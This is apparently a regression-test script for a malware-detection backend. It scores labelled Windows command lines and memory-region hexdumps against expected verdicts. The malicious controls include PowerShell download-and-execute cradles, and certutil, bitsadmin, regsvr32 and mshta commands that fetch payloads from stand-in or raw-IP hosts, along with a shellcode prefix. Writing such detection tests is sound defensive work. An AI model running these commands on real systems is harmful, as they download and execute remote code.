"""Regression check for the detection logic; exits non-zero on any mismatch.

These are behaviour controls, not a benchmark: they guard the two failure modes that
used to dominate the alert list (a filename such as Hidden.kdbx scoring as malicious,
and one shared 64-byte stub being reported as four separate injections).
"""
from __future__ import annotations

from pathlib import Path
import sys

PROJECT_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PROJECT_ROOT / "backend"))

from app.engines.cmdline_engine import CommandLineEngine
from app.engines.memory_engine import MemoryAnomalyEngine, verdict_for

COMMAND_CONTROLS = [
    ("malicious", "powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="),
    ("malicious", 'powershell -c "iex (new-object net.webclient).downloadstring(\'http://185.220.101.4/a\')"'),
    ("malicious", 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication "'),
    ("malicious", "cmd.exe /c certutil -urlcache -f http://evil/a.exe C:\\Users\\Public\\a.exe"),
    ("malicious", "regsvr32.exe /s /u /i:http://evil/x.sct scrobj.dll"),
    ("malicious", "mshta.exe http://185.220.101.4/a.hta"),
    ("malicious", "bitsadmin /transfer j /download http://evil/a.exe C:\\Users\\Public\\a.exe"),
    ("malicious", "C:\\Users\\analyst\\AppData\\Roaming\\svchost.exe"),
    ("malicious", 'powershell -w hidden -c "Invoke-Expression (New-Object Net.WebClient).DownloadString(\'http://evil/a\')"'),
    ("benign", '"C:\\Program Files (x86)\\KeePass Password Safe 2\\KeePass.exe" '
               '"C:\\Users\\SmartNet\\Secrets\\Hidden.kdbx"'),
    ("benign", '"C:\\Windows\\system32\\NOTEPAD.EXE" C:\\Users\\SmartNet\\Secrets\\Hidden.kdbx'),
    ("benign", '"C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe" '
               '--type=crashpad-handler "--user-data-dir=C:\\Users\\SmartNet\\AppData\\Local\\Google\\Chrome\\User Data" /prefetch:7'),
    ("benign", '"C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe" --type=gpu-process '
               '--gpu-preferences=KAAAAAAAAADgAAAwAAAAAAAAYAAAAAAAEAAAAAAAAAAAAAAAAAAAACgAAAAEAAAAIAAAAAAAAAAoAAAAAAAAA'
               'DAAAAAAAAAAOAAAAAAAAAAQAAAAAAAAAAAAAAAFAAAAEAAAAAAAAAAAAAAABgAAABAAAAAAAAAAAQAAAAUAAAAQAAAAAAAAAAEAAAAGAAAA'),
    ("benign", '"C:\\Users\\SmartNet\\Downloads\\DumpIt\\DumpIt.exe"'),
    ("benign", "C:\\Windows\\system32\\svchost.exe -k LocalServiceNoNetwork"),
    ("benign", '"C:\\Program Files\\Windows Media Player\\wmpnetwk.exe"'),
    ("benign", "C:\\Windows\\system32\\taskhost.exe"),
]

SHARED_STUB = (
    "41 ba 80 00 00 00 48 b8 38 a1 88 fe fe 07 00 00 48 ff 20 90 41 ba 81 00 00 00"
)
UNIQUE_SHELLCODE = "fc e8 89 00 00 00 60 31 c0 64 8b 40 30 8b 40 0c 8b 70 14 ad 96 ad 8b 58 10"


def malfind_entry(pid: int, hexdump: str) -> dict:
    return {"PID": pid, "Protection": "PAGE_EXECUTE_READWRITE",
            "CommitCharge": 16, "Start VPN": 60882944, "Hexdump": hexdump}


def main() -> None:
    failures = 0
    command_engine = CommandLineEngine()
    print(f"{'expected':<10}{'score':>8}  {'verdict':<12} command line")
    for expected, line in COMMAND_CONTROLS:
        result = command_engine.analyze_command(line)
        got = "malicious" if result["confidence_score"] >= 55 else "benign"
        failed = got != expected
        failures += failed
        print(f"{expected:<10}{result['confidence_score']:>7.1f}%  {result['verdict']:<12}"
              f"{'  <-- MISMATCH' if failed else ''}  {line[:64]}")

    engine = MemoryAnomalyEngine()
    shared = [malfind_entry(pid, SHARED_STUB) for pid in (1064, 2664, 2376, 928)]
    engine.index_malfind_templates(shared + [malfind_entry(9999, UNIQUE_SHELLCODE)])
    print("\nmemory evidence" + " " * 26 + "score    verdict")
    cases = [
        ("shared stub across four processes", shared, 0.0, 0.0, "BENIGN"),
        ("unique shellcode-sized RWX region", [malfind_entry(9999, UNIQUE_SHELLCODE)], 0.0, 0.0, "SUSPICIOUS"),
        ("unique region + dump model 0.9", [malfind_entry(9999, UNIQUE_SHELLCODE)], 0.9, 0.0, "MALICIOUS"),
        ("behavioural outlier alone", [], 0.0, 1.0, "BENIGN"),
    ]
    for label, entries, dump, outlier, expected in cases:
        artifact = engine.analyze_malfind(entries)["artifact_score"]
        risk, _ = engine.fuse_evidence(artifact, dump, outlier, False)
        verdict, _ = verdict_for(risk)
        failed = verdict != expected
        failures += failed
        print(f"{label:<42}{risk:>6.1f}%  {verdict:<10}{'  <-- MISMATCH' if failed else ''}")

    print(f"\n{'FAILED' if failures else 'PASSED'}: {failures} mismatch(es)")
    raise SystemExit(1 if failures else 0)


if __name__ == "__main__":
    main()
